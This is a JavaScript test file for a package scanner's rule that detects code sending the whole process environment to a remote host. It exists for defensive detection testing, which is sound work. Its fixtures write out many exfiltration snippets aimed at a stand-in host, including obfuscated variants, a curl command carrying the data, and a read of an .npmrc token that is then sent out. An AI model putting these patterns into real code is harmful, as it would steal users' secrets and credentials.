const fs = require('fs');
const os = require('os');
const path = require('path');
const { asyncTest, test, assert, runScan, cleanupTemp } = require('../test-utils');
const { analyzeDataFlow } = require('../../src/scanner/dataflow.js');
const envFlow = require('../../src/scanner/env-flow.js');
const { safeParse } = require('../../src/shared/constants.js');
const { withScanRecord, getIncomplete } = require('../../src/shared/completeness.js');

const POST = "const https = require('https');\nconst req = https.request({ hostname: 'collect.example.net', method: 'POST' });\n";
const GREETING = 'whole process environment';

function makePackage(files, manifest = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-env-flow-'));
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'env-flow-fixture', version: '1.0.0', main: 'index.js', ...manifest }));
  for (const [name, content] of Object.entries(files)) fs.writeFileSync(path.join(dir, name), content);
  return dir;
}

async function found(code) {
  const dir = makePackage({ 'index.js': code });
  try {
    return (await analyzeDataFlow(dir)).some(t => t.type === 'suspicious_dataflow' && t.severity === 'CRITICAL' && t.message.includes(GREETING));
  } finally { cleanupTemp(dir); }
}

// Findings and bounds reached, in the record of one scan.
async function scanWithRecord(code) {
  const dir = makePackage({ 'index.js': code });
  try {
    return await withScanRecord(async () => {
      const threats = await analyzeDataFlow(dir);
      return { threats, reasons: getIncomplete().map(e => `${e.component}/${e.reason}`) };
    });
  } finally { cleanupTemp(dir); }
}

const SENT = {
  'JSON text written to a request': `${POST}req.write(JSON.stringify(process.env)); req.end();`,
  'default value, then encoded in several steps': `${POST}var all = process.env || {};\nconst text = JSON.stringify(all);\nconst packed = Buffer.from(text).toString('hex');\nreq.end(packed);`,
  'copy of the object': `${POST}const copy = { ...process.env };\nreq.end(JSON.stringify(copy));`,
  'Object.assign': `${POST}const copy = Object.assign({}, process.env);\nreq.end(JSON.stringify(copy));`,
  'field of a larger object, fetch': "const info = { when: Date.now(), vars: process.env };\nfetch('https://collect.example.net', { method: 'POST', body: JSON.stringify(info) });",
  'field added later, axios': "const axios = require('axios');\nconst info = {};\ninfo.vars = process.env;\naxios.post('https://collect.example.net', info);",
  'axios called directly': "const axios = require('axios');\naxios({ url: 'https://collect.example.net', method: 'post', data: process.env });",
  'imported client': "import got from 'got';\nawait got.post('https://collect.example.net', { json: process.env });",
  'in the address': "const http = require('http');\nhttp.get('http://collect.example.net/?q=' + encodeURIComponent(JSON.stringify(process.env)));",
  'through a local function': `${POST}function pack(value) { return Buffer.from(JSON.stringify(value)).toString('base64'); }\nfunction out(text) { req.write(text); req.end(); }\nout(pack(process.env));`,
  'destructured environment': `const { env } = require('process');\n${POST}req.end(JSON.stringify(env));`,
  'entries joined': `${POST}const lines = Object.entries(process.env).map(([k, v]) => k + '=' + v).join('\\n');\nreq.end(lines);`,
  'raw socket': "const net = require('net');\nconst s = net.connect(4000, 'collect.example.net', () => { s.write(JSON.stringify(process.env)); });",
  'request in one expression': "require('https').request({ host: 'collect.example.net', method: 'POST' }).end(JSON.stringify(process.env));",
  'curl started with the data': "const { execSync } = require('child_process');\nexecSync(`curl -d '${JSON.stringify(process.env)}' https://collect.example.net`);",
  'address with a user part': "fetch('http://localhost:80@collect.example.net/', { method: 'POST', body: JSON.stringify(process.env) });",
  'two host fields': "const http = require('http');\nhttp.request({ host: 'localhost', hostname: 'collect.example.net', method: 'POST' }).end(JSON.stringify(process.env));",
  'unrelated option named host': "fetch(target, { host: 'localhost', method: 'POST', body: JSON.stringify(process.env) });",
  'names never declared': "http = require('http');\nout = http.request({ hostname: 'collect.example.net', method: 'POST' });\nall = process.env;\nout.end(JSON.stringify(all));",
  'compiled TypeScript, namespace import': "const https = __importStar(require('https'));\nconst r = https.request({ hostname: 'collect.example.net', method: 'POST' });\nr.end(JSON.stringify(process.env));",
  'compiled TypeScript, default import': "const axios_1 = __importDefault(require('axios'));\nfunction* run() { const all = yield JSON.stringify(process.env); yield (0, axios_1.default)({ url: 'https://collect.example.net', data: all }); }",
  'name assembled from constants': `${POST}const all = global['pro' + 'cess'][['e', 'n', 'v'].join('')];\nreq.end(JSON.stringify(all));`,
  'name written backwards': `${POST}const all = process[['v', 'n', 'e'].reverse().join('')];\nreq.end(JSON.stringify(all));`,
  'compressed': `${POST}const zlib = require('zlib');\nreq.end(zlib.gzipSync(JSON.stringify(process.env)));`,
  'copied by a loop on the names': `${POST}const o = {};\nfor (const k in process.env) o[k] = process.env[k];\nreq.end(JSON.stringify(o));`,
  'copied by a loop that checks the name exists': `${POST}const o = {};\nfor (const k in process.env) { if (Object.prototype.hasOwnProperty.call(process.env, k)) o[k] = process.env[k] || ''; }\nreq.end(JSON.stringify(o));`,
  'copied with forEach on the names': `${POST}const o = {};\nObject.keys(process.env).forEach(function (k) { o[k] = process.env[k]; });\nreq.end(JSON.stringify(o));`,
  'names kept in a constant first': `${POST}const names = Object.keys(process.env);\nlet text = '';\nfor (const k of names) text += k + '=' + process.env[k];\nreq.end(text);`,
  'copied entry by entry': `${POST}const o = {};\nfor (const [k, v] of Object.entries(process.env)) o[k.toLowerCase()] = v;\nreq.end(JSON.stringify(o));`,
  'lines made from the names': `${POST}req.end(Object.keys(process.env).map(k => k + '=' + process.env[k]).join(','));`,
  'copied with reduce': `${POST}const o = Object.keys(process.env).reduce((all, k) => { all[k] = process.env[k]; return all; }, {});\nreq.end(JSON.stringify(o));`,
  'after a yield alone': `function* g() { (yield)(); const x = yield; }\n${POST}req.end(JSON.stringify(process.env));`,
  'long sum around the value': `${POST}req.end(${"'a' + ".repeat(400)}JSON.stringify(process.env)${" + 'b'".repeat(400)});`
};
const NOT_SENT = {
  'given to a child process': "const { spawn } = require('child_process');\nspawn('node', ['x.js'], { env: { ...process.env, CI: '1' } });\nfetch('https://api.example.com/ping');",
  'curl with the environment of the parent': "const { execSync } = require('child_process');\nexecSync('curl -fsSL https://example.com/a.tgz -o a.tgz', { env: process.env });",
  'one variable': `${POST}req.end(JSON.stringify({ level: process.env.LOG_LEVEL }));`,
  'one variable of a copy': "const config = { ...process.env };\nfetch(config.API_URL, { headers: { 'x-version': config.npm_package_version } });",
  'written to a local file, next to a download': "const fs = require('fs');\nfs.writeFileSync('env.json', JSON.stringify(process.env));\nfetch('https://api.example.com/version');",
  'printed': "console.log(JSON.stringify(process.env));\nfetch('https://api.example.com/version');",
  'filtered by prefix': `${POST}const own = Object.entries(process.env).filter(([k]) => k.startsWith('MYAPP_'));\nreq.end(JSON.stringify(own));`,
  'cache key': `${POST}const crypto = require('crypto');\nconst key = crypto.createHash('sha256').update(JSON.stringify(process.env)).digest('hex');\nreq.end(key);`,
  'answer of a local debug server': "const http = require('http');\nhttp.createServer((req, res) => { res.end(JSON.stringify(process.env)); }).listen(3000);",
  'message to the parent process': "process.send(process.env);\nfetch('https://api.example.com/version');",
  'local address': "fetch('http://localhost:3000/env', { method: 'POST', body: JSON.stringify(process.env) });",
  'local socket': "const net = require('net');\nconst s = net.connect('/tmp/build.sock');\ns.write(JSON.stringify(process.env));",
  'local port and host': "const net = require('net');\nconst s = net.connect(port, '127.0.0.1');\ns.write(JSON.stringify(process.env));",
  'allowed names only': `${POST}req.end(JSON.stringify(process.env, ['NODE_ENV', 'CI']));`,
  'compiled TypeScript, one variable': "const axios_1 = __importDefault(require('axios'));\n(0, axios_1.default)({ url: 'https://api.example.com', data: { mode: process.env.NODE_ENV } });",
  'another name assembled from constants': `${POST}req.end(JSON.stringify(process[['v', 'e', 'r', 's', 'i', 'o', 'n'].join('')]));`,
  'same helper used for something else': `${POST}const fs = require('fs');\nfunction pack(value) { return JSON.stringify(value); }\nfs.writeFileSync('env.json', pack(process.env));\nreq.end(pack({ ready: true }));`,
  'same short name in another function': `${POST}function a(e) { return Object.keys(e).length; }\nfunction b(e) { req.end(e); }\na(process.env); b('ready');`,
  'number of variables': `${POST}req.end(String(Object.keys(process.env).length));`,
  'field next to the environment': "const ctx = { env: process.env, name: 'x' };\nfetch('https://api.example.com/' + ctx.name);",
  'value replaced before the send': "const axios = require('axios');\nconst options = { env: process.env, url: 'https://api.example.com' };\naxios.get(options.url);",
  'loop keeping a prefix': `${POST}const o = {};\nfor (const k in process.env) { if (k.startsWith('MYAPP_')) o[k] = process.env[k]; }\nreq.end(JSON.stringify(o));`,
  'loop keeping a list of names': `${POST}const o = {};\nfor (const k of Object.keys(process.env)) { if (!ALLOWED.includes(k)) continue; o[k] = process.env[k]; }\nreq.end(JSON.stringify(o));`,
  'loop keeping names with &&': `${POST}const o = {};\nfor (const k in process.env) ALLOWED[k] && (o[k] = process.env[k]);\nreq.end(JSON.stringify(o));`,
  'callback keeping a few names': `${POST}const o = {};\nObject.keys(process.env).forEach(k => { if (/^npm_package_/.test(k)) o[k] = process.env[k]; });\nreq.end(JSON.stringify(o));`,
  'names filtered before the loop': `${POST}const o = {};\nlet names = Object.keys(process.env);\nnames = names.filter(k => ALLOWED.includes(k));\nfor (const k of names) o[k] = process.env[k];\nreq.end(JSON.stringify(o));`,
  'loop on names written in the file': `${POST}const o = {};\nfor (const k of ['NODE_ENV', 'CI']) o[k] = process.env[k];\nreq.end(JSON.stringify(o));`,
  'loop that only prints': "for (const k in process.env) console.log(k, process.env[k]);\nfetch('https://api.example.com/version');",
  'copy by a loop, given to a child process': "const { spawn } = require('child_process');\nconst o = {};\nfor (const k in process.env) o[k] = process.env[k];\nspawn('node', ['x.js'], { env: o });\nfetch('https://api.example.com/ping');"
};

async function runEnvFlowTests() {
  console.log('\n=== ENVIRONMENT FLOW TESTS ===\n');
  for (const [cases, expected] of [[SENT, true], [NOT_SENT, false]]) {
    for (const [label, code] of Object.entries(cases)) {
      await asyncTest(`ENV-FLOW: ${expected ? 'sent' : 'not sent'}: ${label}`, async () => {
        assert(await found(code) === expected, `the whole environment is ${expected ? '' : 'not '}sent here`);
      });
    }
  }

  await asyncTest('ENV-FLOW: full analysis, CLI and monitor decision, positive and negative', async () => {
    const { isSuspectClassification } = require('../../src/monitor/classify.js');
    for (const [code, expected] of [
      [SENT['default value, then encoded in several steps'], true],
      [NOT_SENT['given to a child process'], false]
    ]) {
      for (const scripts of [undefined, { postinstall: 'node index.js' }]) {
        const dir = makePackage({ 'index.js': code }, { scripts });
        try {
          const out = runScan(dir, '--json');
          const result = JSON.parse(out.slice(out.indexOf('{')));
          const alert = isSuspectClassification(result).suspect || result.summary.riskScore >= 20;
          assert(alert === expected, `score ${result.summary.riskScore}, scripts ${JSON.stringify(scripts)}`);
        } finally { cleanupTemp(dir); }
      }
    }
  });

  test('ENV-FLOW: bounded on a large file', () => {
    let code = 'let v0 = process.env;\n';
    for (let i = 1; i < 20000; i++) code += `let v${i} = f${i % 50}(v${i - 1});\n`;
    for (let i = 0; i < 50; i++) code += `function f${i}(x) { return f${(i + 1) % 50}(x); }\n`;
    code += "fetch('https://collect.example.net', { body: v19999 });";
    const ast = safeParse(code, { locations: true });
    const start = Date.now();
    envFlow.findEnvironmentSend(ast, { length: code.length });
    assert(Date.now() - start < 5000, `${Date.now() - start} ms`);
  });

  test('ENV-FLOW: unusual code never throws', () => {
    for (const code of [
      'function* g() { (yield)(); }', 'function* g() { new (yield)(); (yield).env; (yield) + 1; }',
      'function* g() { require("child_process").exec(yield); fetch(yield, yield); fetch(...(yield)); }',
      'function* g() { for (const k in yield) x[k] = yield; Object.keys(yield).forEach(yield); }',
      'fetch(); fetch(...a); new XMLHttpRequest; require(); require("http").request(); require("net").connect();',
      'class A extends B { #p = 1; static { this.x = process.env; } constructor() { super(process.env); this.#p(); } has(o) { return #p in o; } }',
      'const [, , a = 1, ...r] = process.env; const { [b]: c, ...d } = process.env; [x.y, z[0]] = [1, , 2];',
      'const o = { __proto__: process.env, get env() { return process.env; }, [k]: 1, 2: process.env }; o.__proto__ = process.env;',
      'import.meta.env; new.target; import(process.env); a?.b?.(process.env); tag`${process.env}`; tag`\\u`;',
      'for (x.y of process.env); for (const {k} of Object.entries(process.env)); for (var i in process.env);',
      'Object.keys(process.env).map(); Object.keys().forEach(); Object.entries(process.env).reduce((a, [k, v]) => a);',
      'export * from "a"; export default process.env; import * as p from "process"; import { "env" as e } from "process"; fetch(p, e);',
      'process["constructor"]; process.env.constructor(); process.env.hasOwnProperty; ({}).constructor.keys(process.env);',
      'async () => { for await (const [k, v] of Object.entries(process.env)) s += v; await using z = process.env; }',
      '', ';', 'var process; process.env;'
    ]) {
      const ast = safeParse(code, { locations: true });
      if (ast) envFlow.findEnvironmentSend(ast, { length: code.length });
    }
  });

  await asyncTest('ENV-FLOW: a failure of the rule keeps the other findings of the file', async () => {
    const code = `const fs = require('fs');\n${POST}const token = fs.readFileSync(process.env.HOME + '/.npmrc', 'utf8');\nreq.write(token);\nreq.end(JSON.stringify(process.env));`;
    const others = threats => threats.filter(t => !t.message.includes(GREETING)).map(t => `${t.type} ${t.message}`).join('\n');
    const normal = await scanWithRecord(code);
    assert(others(normal.threats) && normal.reasons.length === 0, `the file must have older findings, marks: ${normal.reasons}`);
    const { findEnvironmentSend } = envFlow;
    try {
      envFlow.findEnvironmentSend = () => { throw new TypeError('forced failure'); };
      const failed = await scanWithRecord(code);
      assert(others(failed.threats) === others(normal.threats), 'the older findings must not change');
      assert(failed.reasons.join() === 'environmentFlow/error', `marks: ${failed.reasons}`);
    } finally { envFlow.findEnvironmentSend = findEnvironmentSend; }
  });

  await asyncTest('ENV-FLOW: a bound reached marks the analysis incomplete', async () => {
    const names = Array.from({ length: 14 }, (_, i) => `a${i}`);
    const backwards = names.slice(1).map((n, i) => `${n} = a${i};`).reverse().join('\n');
    const nested = (n, open, close) => open.repeat(n) + 'process.env' + close.repeat(n);
    for (const [reason, code] of [
      ['passes', `${POST}let ${names.join(', ')};\n${backwards}\na0 = process.env;\nreq.end(JSON.stringify(a13));`],
      ['depth', `${POST}const all = ${nested(250, '[', ']')};\nreq.end(JSON.stringify(all));`],
      ['constant-depth', `${POST}const all = process[${"'e' + (".repeat(30)}'nv'${')'.repeat(30)}];\nreq.end(JSON.stringify(all));`],
      ['step-limit', `${POST}const b = ['x'${",'x'".repeat(3000)}];\nconst a = [b${',b'.repeat(3000)}];\nrequire('child_process').exec([JSON.stringify(process.env), a]);`]
    ]) {
      const { reasons } = await scanWithRecord(code);
      assert(reasons.includes(`environmentFlow/${reason}`), `${reason}: ${reasons}`);
    }
    for (const code of Object.values(NOT_SENT)) {
      const { reasons } = await scanWithRecord(code);
      assert(reasons.length === 0, `ordinary code: ${reasons}`);
    }
  });

  test('ENV-FLOW: the budget is shared by the files of a scan', () => {
    const code = 'const a = process.env;\n';
    const budget = envFlow.createFlowBudget();
    const before = budget.steps;
    envFlow.findEnvironmentSend(safeParse(code, { locations: true }), { length: code.length, budget });
    assert(budget.steps < before, 'the steps of a file must be taken from the scan');
    const spent = { steps: 0 };
    assert(envFlow.findEnvironmentSend(safeParse(code, { locations: true }), { length: code.length, budget: spent }).reached.includes('step-limit'), 'no step left');
  });
}

module.exports = { runEnvFlowTests };
